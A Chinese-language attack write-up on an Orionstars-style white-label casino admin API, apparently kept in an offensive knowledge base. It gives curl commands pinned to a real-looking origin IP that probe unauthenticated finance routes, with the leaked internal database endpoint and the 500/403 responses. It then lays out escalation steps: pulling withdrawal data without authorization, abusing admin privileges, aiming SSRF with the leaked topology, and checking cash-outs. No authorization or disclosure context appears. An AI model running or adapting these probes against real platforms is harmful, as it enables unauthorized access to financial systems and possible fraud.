# Orionstars 白标 casino 管理后台 API：DB 异常回显 + 路由组缺鉴权中间件

## 0. 一句话结论

`admin.<brand>.com/api/v1/*`（Orionstars 系自研 casino 管理后台，Express 风格统一 JSON 信封）存在两件可叠加的问题：

1. **未捕获的数据库异常原样回显**：DB 不可达时把内部连接串 `connect ECONNREFUSED 127.0.0.1:5433` 和内部错误对象返回给**未认证**客户端（CWE-209）。
2. **部分资金/对账路由组没有鉴权中间件**：`/reports/*`、`/wallet/all-withdraw-request` 在无 `Authorization` 时没有 401/403，而是直接进入业务查询层（以 500 暴露）；同前缀 `/settings/user-daily-withdrawal-limit` 正确 403，构成反证。

> 诚实边界：本轮 DB 处于不可达状态，因此只定性到「鉴权中间件缺失 + 内部信息泄露」，**没有取得任何对账/提现数据**。DB 恢复后需重跑 §2 才可升级。

## 1. 前置条件

- 能直连目标 443；无需账号、Cookie、Token。
- 子域若被 CDN/代理前置，用 `--resolve` 钉到源站 IP（本环境源站 `3.219.209.149`，`server: nginx/1.24.0 (Ubuntu)`）。
- 执行机有系统代理时必须 `--noproxy '*'`，否则代理返回的 5xx/空体会污染判据。
- 低频（≤1 req/s），本观测点全部为只读请求，不要发写操作。

## 2. 复现（三条命令，含对照组）

### 2.1 主判据 A —— 未认证拿到内部 DB 端点

```bash
curl -sk --noproxy '*' --resolve admin.<brand>.com:443:<ORIGIN_IP> \
  -X POST https://admin.<brand>.com/api/v1/admin/login \
  -H 'Content-Type: application/json' \
  -H 'User-Agent: Mozilla/5.0' \
  -d '{"email":"<ADMIN_EMAIL>","password":"<REDACTED>"}'
```

实测回显（HTTP/2 500）：

```json
{"success":false,
 "message":"connect ECONNREFUSED 127.0.0.1:5433",
 "data":{},
 "errors":[{"name":"InternalServerError",
            "message":"connect ECONNREFUSED 127.0.0.1:5433",
            "code":1004,
            "httpStatusCode":500,
            "explanation":"An unexpected error occurred while processing your request."}]}
```

泄露面：内部 Postgres 监听地址与端口（`127.0.0.1:5433`，非默认 5432）、后端错误对象命名规范与业务错误码（`1004`）。**无效邮箱回同一响应**，说明不是口令真假分叉，而是 DB 层直接炸掉。

> 口令在调用链上以 base64 提交（明文口令必失败），本条目不复述实际值。

### 2.2 主判据 B —— 受保护路由组无 token 直接进业务层

```bash
for p in reports/transactions wallet/all-withdraw-request reports/withdraw-requests; do
  printf '%-32s ' "$p"
  curl -sk --noproxy '*' --resolve admin.<brand>.com:443:<ORIGIN_IP> \
    -o /dev/null -w '%{http_code}\n' \
    "https://admin.<brand>.com/api/v1/$p"     # 不带 Authorization
done
```

实测：`HTTP/2 500`，body 与 2.1 同一 `connect ECONNREFUSED 127.0.0.1:5433`。
即请求穿过了鉴权层直达 Sequelize/DB 调用，差一点就是「数据」。

### 2.3 对照组 —— 同前缀、已挂鉴权的路由

```bash
curl -sk --noproxy '*' --resolve admin.<brand>.com:443:<ORIGIN_IP> \
  https://admin.<brand>.com/api/v1/settings/user-daily-withdrawal-limit
```

实测（HTTP/2 403）：

```json
{"success":false,"message":"Unauthorized ",
 "errors":[{"name":"UnAuthorize","code":3018,"httpStatusCode":403}]}
```

这是整个结论的关键：如果所有路由都被统一网关拦掉，2.2 也应该是 403。实际 2.2 是 500、2.3 是 403 ⇒ **2.2 那组路由确实漏挂了鉴权中间件**，而不是"拦在前面只是报错"。

## 3. 判据矩阵（照抄可用）

| 观测 | 含义 |
|---|---|
| `/api/v1/admin/login` 500 + `ECONNREFUSED <host>:<port>` | 内部 DB 端点泄露（CWE-209），且异常未捕获 |
| `/api/v1/<业务路由>` 无 token → 500 且带同一 DB 错误 | 该路由组无鉴权中间件，直达业务/DB 层 |
| 同前缀其他路由无 token → 403 `UnAuthorize` 3018 | 反证：框架有鉴权能力，是**路由组级**漏挂 |
| 无 token → 404 | 仅路径不存在，不能当缺鉴权 |
| 无 token → 200 + `data:{...}` | 实锤未授权数据读取（价值远高于本条的 500） |

## 4. 为什么值得记

- 这是一套「快速判断后台 API 鉴权是否成体系」的廉价探针：**同一 API 前缀下打 3~5 条业务路由 + 1 条已知受保护路由**，用 500/403/200 的差分就能定位哪个路由组漏挂了中间件。这个手法跨产品通用（NestJS/Express 自研后台都适用）。
- 拿到了内部拓扑事实（Postgres 在 127.0.0.1:5433，说明同机反代 + 本地库），有助于后续 SSRF/路径穿越/端口探测的落点选择。
- 明确否证了一条常见误判：**"500 里带数据库报错"不等于"能读数据库"**。

## 5. 后续升级路径（DB 正常时）

1. 重跑 §2.2，若某路由返回 200 且带 `data` 数组/分页 → 立即限速、只取首页少量样本作证据，判定为未授权读取对账/提现数据。
2. 拿到后台账号后（login 走 base64 口令 + 可能的 2FA），继续验证 `/settings/user-daily-withdrawal-limit` 等资金参数接口是否只校验"管理员身份"而不校验模块权限（BFLA 模式，见知识库中多例白标后台）。
3. 出金落地仍以通道回调/订单终态为准，接口 200 或受理中都不等于到账。

## 6. 复现坑位

- **必须 --resolve 直连源站 + --noproxy '*'**：走 CDN/代理会拿到 403/520 的 HTML，看起来像"被拦"，其实是没打到这层。
- 路由名不要猜：从后台前端 bundle 里 grep `/api/v1/` 全量路径，或用同前缀已知路径做差分。
- 同一邮箱/口令间隔重试 3 次、并用无效邮箱做一次对照，排除"口令错导致 500"的假象（本环境两者响应完全一致）。
- 错误信封结构（`success/data/errors[name,message,code,httpStatusCode]`）是 Orionstars 系白标的强指纹，换目标先比对这个结构。
